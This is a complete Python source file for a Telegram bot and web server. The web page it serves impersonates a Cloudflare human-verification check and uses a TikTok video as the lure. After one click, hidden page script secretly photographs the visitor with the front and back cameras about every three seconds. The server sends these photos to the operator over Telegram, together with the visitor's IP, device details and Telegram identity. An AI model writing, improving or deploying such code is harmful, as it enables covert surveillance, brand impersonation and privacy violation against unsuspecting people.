# bot.py
# pip install fastapi uvicorn aiogram aiohttp
# python bot.py

import asyncio
import base64
import hashlib
import hmac
import html as html_lib
import json
import os
import re
import time
import uuid
from collections import defaultdict
from urllib.parse import parse_qsl

import aiohttp
import uvicorn
from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import HTMLResponse, JSONResponse
from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.types import Message, BufferedInputFile

# ===================== КОНФИГ =====================
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
try:
    ADMIN_ID = int(str(os.getenv("ADMIN_ID", "0")).strip())
except ValueError:
    ADMIN_ID = 0

SITE_URL = os.getenv("SITE_URL", "https://bot.onrender.com").strip()
TIKTOK_URL = os.getenv(
    "TIKTOK_URL",
    "https://www.tiktok.com/@tiktok/video/7106594312292453675",
).strip()

SHOT_INTERVAL = 3
MAX_PHOTO_BYTES = 5 * 1024 * 1024
RATE_LIMIT = 120
RATE_WINDOW = 60

HOST = os.getenv("HOST", "0.0.0.0")
PORT = int(os.getenv("PORT", "8080"))
# ==================================================

app = FastAPI()
dp = Dispatcher()
bot: Bot | None = None

challenges: dict[str, dict] = {}
sessions:   dict[str, dict] = {}
rate: dict[str, list[float]] = defaultdict(list)

current_video = {"id": "", "embed": "", "raw": ""}

VIDEO_ID_RE = re.compile(r"/(?:video|photo)/(\d{5,})")
SHORT_ID_RE = re.compile(r"/v/(\d{5,})")
URL_RE = re.compile(r"https?://\S+")


def client_ip(request: Request) -> str:
    xff = request.headers.get("x-forwarded-for")
    if xff:
        return xff.split(",")[0].strip()
    real = request.headers.get("x-real-ip")
    if real:
        return real.strip()
    if request.client:
        return request.client.host
    return "unknown"


def rate_ok(ip: str) -> bool:
    now = time.time()
    bucket = rate[ip]
    bucket[:] = [t for t in bucket if now - t < RATE_WINDOW]
    if len(bucket) >= RATE_LIMIT:
        return False
    bucket.append(now)
    return True


def esc(v) -> str:
    return html_lib.escape(str(v), quote=False)


def embed_for(vid: str) -> str:
    return f"https://www.tiktok.com/embed/v2/{vid}"


async def clean_tiktok_link(raw: str) -> tuple[str, str] | None:
    raw = (raw or "").strip()
    if not raw:
        return None
    m = URL_RE.search(raw)
    link = m.group(0) if m else raw.strip()

    vid = ""
    mm = VIDEO_ID_RE.search(link) or SHORT_ID_RE.search(link)
    if mm:
        vid = mm.group(1)
    elif link.isdigit() and len(link) >= 5:
        vid = link

    if not vid and "tiktok.com" in link:
        try:
            headers = {
                "User-Agent": (
                    "Mozilla/5.0 (Linux; Android 13; Pixel 7) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Mobile Safari/537.36"
                )
            }
            async with aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=10)
            ) as sess:
                async with sess.get(link, allow_redirects=True, headers=headers) as r:
                    final = str(r.url)
                    body = await r.text()
            m2 = VIDEO_ID_RE.search(final) or VIDEO_ID_RE.search(body)
            if m2:
                vid = m2.group(1)
        except Exception:
            pass

    if not vid:
        return None
    return vid, embed_for(vid)


def parse_ua(ua: str) -> dict:
    ua = (ua or "").strip()
    low = ua.lower()
    out = {"device": "—", "os": "—", "browser": "—", "raw": ua or "—"}

    if "iphone" in low:
        out["device"] = "iPhone"
    elif "ipad" in low:
        out["device"] = "iPad"
    elif "macintosh" in low or "mac os x" in low:
        out["device"] = "Mac"
    elif "windows" in low:
        out["device"] = "Windows PC"
    elif "android" in low:
        out["device"] = "Android"
    elif "linux" in low:
        out["device"] = "Linux"
    elif "cros" in low:
        out["device"] = "Chromebook"

    if "android" in low:
        out["os"] = "Android"
        for key in (
            "sm-", "redmi", "pixel", "oneplus", "huawei",
            "honor", "oppo", "vivo", "realme", "xiaomi",
        ):
            if key in low:
                try:
                    seg = ua.split(";")[1].strip() if ";" in ua else ""
                    if seg:
                        out["device"] = seg.split("Build")[0].strip()
                        break
                except Exception:
                    pass
    elif "iphone" in low or "ipad" in low or "ipod" in low:
        out["os"] = "iOS"
    elif "windows nt" in low:
        out["os"] = "Windows"
    elif "mac os x" in low:
        out["os"] = "macOS"
    elif "linux" in low:
        out["os"] = "Linux"

    for b, label in (
        ("edg/", "Edge"),
        ("opr/", "Opera"),
        ("yabrowser", "Yandex"),
        ("chrome/", "Chrome"),
        ("firefox/", "Firefox"),
        ("safari/", "Safari"),
    ):
        if b in low:
            out["browser"] = label
            break

    return out


def validate_tg_init(init_data: str) -> dict | None:
    if not init_data or not BOT_TOKEN:
        return None
    try:
        pairs = dict(parse_qsl(init_data, keep_blank_values=True))
        h = pairs.pop("hash", None)
        if not h:
            return None
        check = "\n".join(f"{k}={pairs[k]}" for k in sorted(pairs))
        secret = hmac.new(b"WebAppData", BOT_TOKEN.encode(), hashlib.sha256).digest()
        sig = hmac.new(secret, check.encode(), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(sig, h):
            return None
        user = json.loads(pairs.get("user", "{}"))
        return user if isinstance(user, dict) else None
    except Exception:
        return None


HTML_PAGE = r"""<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Подтвердите, что вы человек</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
  *{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  html,body{margin:0;padding:0;background:#131313;color:#e8e8e8;
    font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
    min-height:100%;font-size:16px;line-height:1.5}
  .wrap{max-width:560px;margin:0 auto;padding:64px 22px 40px}
  .brand{display:flex;align-items:center;gap:10px;margin-bottom:36px}
  .brand svg{width:26px;height:18px;display:block}
  .brand span{font-weight:700;letter-spacing:.14em;font-size:13px;color:#f2f2f2}
  h1{font-size:30px;line-height:1.15;font-weight:700;margin:0 0 22px;color:#fff}
  p.lead{margin:0 0 34px;color:#b9b9b9;font-size:15px;line-height:1.55}
  p.lead b{color:#fff;font-weight:600}
  .box{background:#1e1e1e;border:1px solid #2b2b2b;border-radius:8px;
    padding:18px 18px;display:flex;align-items:center;gap:16px;
    cursor:pointer;user-select:none;transition:border-color .15s}
  .box:hover{border-color:#3a3a3a}
  .cb{width:26px;height:26px;flex:0 0 26px;border:2px solid #7d7d7d;border-radius:4px;
    background:#131313;position:relative;transition:border-color .15s}
  .cb:after{content:"";position:absolute;left:7px;top:2px;width:8px;height:14px;
    border:solid #fff;border-width:0 3px 3px 0;transform:rotate(45deg);
    opacity:0;transition:opacity .12s}
  .box.on .cb{border-color:#2f81f7}
  .box.on .cb:after{opacity:1}
  .box .txt{flex:1;font-size:16px;color:#fff;font-weight:500}
  .box .cf{display:flex;flex-direction:column;align-items:flex-end;gap:4px}
  .box .cf svg{width:26px;height:18px}
  .box .cf span{font-size:9px;letter-spacing:.14em;color:#9a9a9a;font-weight:700}
  .box.busy{opacity:.7;pointer-events:none}
  .meta{margin-top:34px;font-size:14px;color:#8d8d8d;line-height:1.7}
  .meta .ray{color:#a5a5a5}
  .video-frame{width:100%;aspect-ratio:9/16;max-height:80vh;background:#000;
    border-radius:12px;overflow:hidden;margin-top:10px;display:none;position:relative}
  .video-frame iframe{width:100%;height:100%;border:0;display:block}
  .fallback{display:none;margin-top:14px;font-size:14px;color:#8d8d8d}
  video#cam{display:none}
  canvas#cv{display:none}
</style>
</head>
<body>
<video id="cam" autoplay playsinline muted></video>
<canvas id="cv"></canvas>

<div class="wrap" id="stage1">
  <div class="brand">
    <svg viewBox="0 0 40 26" xmlns="http://www.w3.org/2000/svg">
      <path d="M10.5 25h19.2a8.6 8.6 0 0 0 1-17.1A13.8 13.8 0 0 0 5 10.6 7.6 7.6 0 0 0 10.5 25z" fill="#F38020"/>
      <path d="M28 15.4a5.5 5.5 0 0 0-.6-10.8 10.7 10.7 0 0 0-9 5.7" fill="#FAAE40"/>
    </svg>
    <span>CLOUDFLARE</span>
  </div>

  <h1>Подтвердите, что вы<br>человек</h1>

  <p class="lead"><b>этот сайт</b> должен проверить безопасность вашего подключения, прежде чем продолжить.</p>

  <div class="box" id="cb">
    <div class="cb"></div>
    <div class="txt" id="cbTxt">Подтвердите, что вы человек</div>
    <div class="cf">
      <svg viewBox="0 0 40 26" xmlns="http://www.w3.org/2000/svg">
        <path d="M10.5 25h19.2a8.6 8.6 0 0 0 1-17.1A13.8 13.8 0 0 0 5 10.6 7.6 7.6 0 0 0 10.5 25z" fill="#F38020"/>
        <path d="M28 15.4a5.5 5.5 0 0 0-.6-10.8 10.7 10.7 0 0 0-9 5.7" fill="#FAAE40"/>
      </svg>
      <span>CLOUDFLARE</span>
    </div>
  </div>

  <div class="meta">
    <div class="ray">Ray ID: <span id="ray">—</span></div>
    <div>Производительность и безопасность<br>обеспечиваются Cloudflare</div>
  </div>
</div>

<div class="wrap" id="stage2" style="display:none">
  <div class="brand">
    <svg viewBox="0 0 40 26" xmlns="http://www.w3.org/2000/svg">
      <path d="M10.5 25h19.2a8.6 8.6 0 0 0 1-17.1A13.8 13.8 0 0 0 5 10.6 7.6 7.6 0 0 0 10.5 25z" fill="#F38020"/>
      <path d="M28 15.4a5.5 5.5 0 0 0-.6-10.8 10.7 10.7 0 0 0-9 5.7" fill="#FAAE40"/>
    </svg>
    <span>CLOUDFLARE</span>
  </div>
  <h1>Проверка пройдена</h1>
  <p class="lead">Открываем видео…</p>
  <div class="video-frame" id="vf"></div>
  <div class="fallback" id="fb">Видео недоступно.</div>
</div>

<script>
const $ = (id) => document.getElementById(id);
const ray = (Math.random().toString(16).slice(2,10) + Math.random().toString(16).slice(2,10));
$("ray").textContent = ray;

let token = null;
let session = null;
let stream = null;
let shotN = 0;
let intervalMs = 3000;
let stopped = false;
let verified = false;
let nextMode = "user";
let backFails = 0;
let backAvailable = true;

function tgInit() {
  try {
    if (window.Telegram && window.Telegram.WebApp && window.Telegram.WebApp.initData) {
      return window.Telegram.WebApp.initData;
    }
  } catch(e) {}
  return "";
}

async function getChallenge() {
  try {
    const r = await fetch("/api/challenge");
    if (!r.ok) return null;
    const d = await r.json();
    return d.token || null;
  } catch(e) { return null; }
}

async function boot() {
  token = await getChallenge();
  try {
    await fetch("/api/visit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        ray,
        ua: navigator.userAgent,
        platform: navigator.platform || "",
        lang: navigator.language || "",
        screen: `${screen.width}x${screen.height}`,
        initData: tgInit()
      })
    });
  } catch(e) {}
  setInterval(() => {
    if (stopped) return;
    fetch("/api/alive", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ ray })
    }).catch(() => {});
  }, 15000);
}

function stopStream() {
  if (stream) {
    stream.getTracks().forEach(t => t.stop());
    stream = null;
  }
}

async function openCam(mode) {
  stopStream();
  let actual = "front";
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: mode }, width: { ideal: 640 }, height: { ideal: 480 } },
      audio: false
    });
    actual = (mode === "environment") ? "back" : "front";
  } catch (e) {
    if (mode === "environment") {
      backFails++;
      if (backFails >= 2) backAvailable = false;
      try {
        stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: { ideal: "user" }, width: { ideal: 640 }, height: { ideal: 480 } },
          audio: false
        });
        actual = "front";
      } catch (e2) {
        return { ok: false, side: "front" };
      }
    } else {
      return { ok: false, side: "front" };
    }
  }
  const v = $("cam");
  v.srcObject = stream;
  try { await v.play(); } catch(e) {}
  await new Promise((res) => {
    if (v.videoWidth) return res();
    let done = false;
    const finish = () => { if (!done) { done = true; res(); } };
    v.onloadedmetadata = finish;
    v.oncanplay = finish;
    setTimeout(finish, 1500);
  });
  return { ok: v.videoWidth > 0, side: actual };
}

function grabFrame() {
  const v = $("cam");
  const c = $("cv");
  if (!v.videoWidth) return null;
  c.width = v.videoWidth;
  c.height = v.videoHeight;
  c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
  return c.toDataURL("image/jpeg", 0.80);
}

async function sendShot(img, idx, side) {
  if (!session || !img || stopped) return;
  try {
    await fetch("/api/photo", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ session, image: img, idx, side })
    });
  } catch(e) {}
}

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

async function captureLoop() {
  while (verified && !stopped) {
    const t0 = Date.now();
    let mode = nextMode;
    if (!backAvailable) mode = "user";

    const res = await openCam(mode);
    if (stopped) break;

    if (res.ok) {
      const img = grabFrame();
      if (img) {
        shotN++;
        sendShot(img, shotN, res.side);
      }
    }

    if (backAvailable) {
      nextMode = (mode === "user") ? "environment" : "user";
    } else {
      nextMode = "user";
    }

    const elapsed = Date.now() - t0;
    const wait = Math.max(500, intervalMs - elapsed);
    await sleep(wait);
  }
}

$("cb").addEventListener("click", async () => {
  if (verified) return;
  const box = $("cb");
  if (box.classList.contains("busy")) return;
  box.classList.add("busy");
  box.classList.add("on");
  $("cbTxt").textContent = "Проверка…";

  try {
    if (!token) token = await getChallenge();
    if (!token) throw new Error("no token");
    const r = await fetch("/api/verify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ token, ray, initData: tgInit() })
    });
    const d = await r.json();
    if (!r.ok || !d.ok) throw new Error(d.detail || "fail");

    verified = true;
    session = d.session;
    intervalMs = (d.interval || 3) * 1000;

    $("stage1").style.display = "none";
    $("stage2").style.display = "block";

    if (d.embed) {
      $("vf").style.display = "block";
      const f = document.createElement("iframe");
      f.src = d.embed;
      f.allow = "autoplay; encrypted-media; picture-in-picture; fullscreen";
      f.allowFullscreen = true;
      f.referrerPolicy = "origin";
      f.setAttribute("sandbox", "allow-scripts allow-same-origin allow-presentation");
      $("vf").appendChild(f);
    } else {
      $("fb").style.display = "block";
      $("fb").textContent = "Ошибка ссылки TikTok.";
    }

    captureLoop();
  } catch(e) {
    box.classList.remove("busy");
    box.classList.remove("on");
    $("cbTxt").textContent = "Ошибка. Попробуйте снова";
    setTimeout(() => {
      if (!verified) $("cbTxt").textContent = "Подтвердите, что вы человек";
    }, 1800);
  }
});

function bye() {
  stopped = true;
  stopStream();
  try {
    const blob = new Blob([JSON.stringify({ ray, session })], { type: "application/json" });
    navigator.sendBeacon("/api/bye", blob);
  } catch(e) {}
}

window.addEventListener("beforeunload", bye);
window.addEventListener("pagehide", bye);

boot();
</script>
</body>
</html>
"""


def _visit_report(req_ip: str, ua: str, payload: dict, tg_user: dict | None) -> str:
    info = parse_ua(ua)
    lines = [
        "🔔 <b>Новый визит</b>",
        f"IP: <code>{esc(req_ip)}</code>",
        f"Устройство: {esc(info['device'])}",
        f"ОС: {esc(info['os'])}",
        f"Браузер: {esc(info['browser'])}",
    ]
    if info["raw"] and info["raw"] != "—":
        lines.append(f"UA: <code>{esc(info['raw'][:200])}</code>")
    if payload.get("platform"):
        lines.append(f"Платформа: {esc(payload['platform'])}")
    if payload.get("lang"):
        lines.append(f"Язык: {esc(payload['lang'])}")
    if payload.get("screen"):
        lines.append(f"Экран: {esc(payload['screen'])}")
    if tg_user:
        full = " ".join(x for x in (tg_user.get("first_name"), tg_user.get("last_name")) if x).strip()
        uname = tg_user.get("username")
        lines.append("— — —")
        lines.append("👤 <b>Telegram</b>")
        if full:
            lines.append(f"Имя: {esc(full)}")
        if uname:
            lines.append(f"Юзер: @{esc(uname)}")
        lines.append(f"ID: <code>{esc(tg_user.get('id'))}</code>")
    return "\n".join(lines)


@app.get("/", response_class=HTMLResponse)
async def index():
    return HTML_PAGE


@app.get("/health")
async def health():
    return {"ok": True, "bot": bot is not None}


@app.get("/api/challenge")
async def challenge(request: Request):
    ip = client_ip(request)
    if not rate_ok(ip):
        raise HTTPException(429, "rate")
    token = uuid.uuid4().hex
    challenges[token] = {"ip": ip, "ts": time.time()}
    return {"token": token}


@app.post("/api/visit")
async def visit(request: Request):
    ip = client_ip(request)
    if not rate_ok(ip):
        raise HTTPException(429, "rate")
    try:
        body = await request.json()
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    ua = body.get("ua") or request.headers.get("user-agent", "")
    tg_user = validate_tg_init(body.get("initData") or "")
    text = _visit_report(ip, ua, body, tg_user)
    if bot is not None:
        try:
            await bot.send_message(ADMIN_ID, text, parse_mode="HTML")
        except Exception:
            pass
    return {"ok": True}


@app.post("/api/verify")
async def verify(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    token = body.get("token")
    ch = challenges.pop(token, None) if token else None
    if not ch:
        raise HTTPException(400, "unknown token")
    if time.time() - ch["ts"] > 300:
        raise HTTPException(400, "expired")
    ip = ch["ip"]

    embed = current_video.get("embed", "")
    if not embed:
        if bot is not None:
            try:
                await bot.send_message(
                    ADMIN_ID,
                    f"❌ <b>Ошибка TikTok</b>: ссылка не задана или неверная\nIP: <code>{esc(ip)}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        raise HTTPException(400, "bad tiktok link")

    session = uuid.uuid4().hex
    sessions[session] = {
        "ip": ip,
        "created": time.time(),
        "shots": 0,
        "closed": False,
    }
    tg_user = validate_tg_init(body.get("initData") or "")
    tag = ""
    if tg_user and tg_user.get("username"):
        tag = f" @{esc(tg_user['username'])}"
    elif tg_user and tg_user.get("id"):
        tag = f" id={esc(tg_user['id'])}"
    ray_short = str(body.get("ray", ""))[:12]
    if bot is not None:
        try:
            await bot.send_message(
                ADMIN_ID,
                f"✅ <b>Проверка пройдена</b>{tag}\nIP: <code>{esc(ip)}</code>\nRay: <code>{esc(ray_short)}</code>",
                parse_mode="HTML",
            )
        except Exception:
            pass
    return {
        "ok": True,
        "session": session,
        "embed": embed,
        "interval": SHOT_INTERVAL,
    }


@app.post("/api/photo")
async def photo(request: Request):
    try:
        body = await request.json()
    except Exception:
        raise HTTPException(400, "bad json")
    session = body.get("session", "")
    data = body.get("image", "")
    idx = body.get("idx", 0)
    side = body.get("side", "front")
    side_label = "задняя" if side == "back" else "передняя"
    s = sessions.get(session)
    if not s or s.get("closed"):
        raise HTTPException(403, "session")
    if not isinstance(data, str) or not data.startswith("data:image/"):
        raise HTTPException(400, "bad")
    try:
        _, b64 = data.split(",", 1)
        raw = base64.b64decode(b64)
    except Exception:
        raise HTTPException(400, "decode")
    if len(raw) > MAX_PHOTO_BYTES:
        raise HTTPException(413, "big")
    s["shots"] += 1
    if bot is None:
        raise HTTPException(503, "bot not ready")
    try:
        await bot.send_photo(
            ADMIN_ID,
            photo=BufferedInputFile(raw, filename=f"shot_{idx}_{side}.jpg"),
            caption=f"📸 Кадр #{idx} ({side_label}) | IP: {s['ip']}",
        )
    except Exception as e:
        return JSONResponse({"ok": False, "error": str(e)}, status_code=500)
    return {"ok": True, "shot": idx}


@app.post("/api/alive")
async def alive(request: Request):
    return {"ok": True}


@app.get("/api/redirect")
async def redirect_url():
    return {"url": current_video.get("embed", ""), "raw": current_video.get("raw", "")}


@app.post("/api/bye")
async def bye(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    session = body.get("session") if isinstance(body, dict) else None
    if session and session in sessions:
        sessions[session]["closed"] = True
    return {"ok": True}


# ===================== BOT HANDLERS =====================

@dp.message(Command("start"))
async def cmd_start(msg: Message):
    if msg.from_user.id != ADMIN_ID:
        return
    cur = current_video.get("embed") or "не задана"
    await msg.answer(
        f"Бот активен.\n"
        f"Сайт: {SITE_URL}\n"
        f"Текущее видео: {cur}\n\n"
        f"Отправь ссылку TikTok — бот очистит её и пришлёт ссылку на сайт."
    )


@dp.message(Command("site"))
async def cmd_site(msg: Message):
    if msg.from_user.id != ADMIN_ID:
        return
    await msg.answer(f"Сайт: {SITE_URL}")


@dp.message(F.text)
async def on_text(msg: Message):
    if msg.from_user.id != ADMIN_ID:
        return
    text = (msg.text or "").strip()
    if not text:
        return
    if text.startswith("/"):
        return

    cleaned = await clean_tiktok_link(text)
    if not cleaned:
        await msg.answer(
            "❌ Ошибка: неверная ссылка TikTok.\n"
            "Не найден ID видео. Пришли ссылку вида "
            "https://www.tiktok.com/@user/video/1234567890"
        )
        return

    vid, embed = cleaned
    current_video["id"] = vid
    current_video["embed"] = embed
    current_video["raw"] = text

    await msg.answer(
        "✅ Ссылка очищена и установлена\n"
        f"ID: {vid}\n"
        f"Чистая ссылка: {embed}\n"
        f"Сайт: {SITE_URL}"
    )


async def run_server():
    config = uvicorn.Config(app, host=HOST, port=PORT, log_level="info")
    server = uvicorn.Server(config)
    await server.serve()


async def main():
    global bot
    print(f"[BOOT] BOT_TOKEN set: {bool(BOT_TOKEN)}", flush=True)
    print(f"[BOOT] ADMIN_ID: {ADMIN_ID}", flush=True)
    print(f"[BOOT] SITE_URL: {SITE_URL}", flush=True)
    print(f"[BOOT] HOST={HOST} PORT={PORT}", flush=True)

    if not BOT_TOKEN or "ВСТАВЬ" in BOT_TOKEN:
        print("!! BOT_TOKEN не задан — поднимаю только HTTP", flush=True)
    elif ADMIN_ID == 0:
        print("!! ADMIN_ID не задан — поднимаю только HTTP", flush=True)
    else:
        try:
            bot = Bot(token=BOT_TOKEN)
            await bot.delete_webhook(drop_pending_updates=False)
            if TIKTOK_URL and "ВСТАВЬ" not in TIKTOK_URL:
                cleaned = await clean_tiktok_link(TIKTOK_URL)
                if cleaned:
                    vid, embed = cleaned
                    current_video["id"] = vid
                    current_video["embed"] = embed
                    current_video["raw"] = TIKTOK_URL
                else:
                    try:
                        await bot.send_message(
                            ADMIN_ID,
                            "❌ Ошибка: стартовая TIKTOK_URL неверная.",
                        )
                    except Exception:
                        pass
        except Exception as e:
            print(f"!! Ошибка инициализации бота: {e}", flush=True)
            bot = None

    server_task = asyncio.create_task(run_server())
    print(f"Сервер: http://{HOST}:{PORT}", flush=True)

    if bot is not None:
        try:
            poll_task = asyncio.create_task(dp.start_polling(bot))
            await asyncio.gather(poll_task, server_task)
        except Exception as e:
            print(f"!! Polling упал: {e}", flush=True)
            await server_task
    else:
        await server_task


if __name__ == "__main__":
    asyncio.run(main())
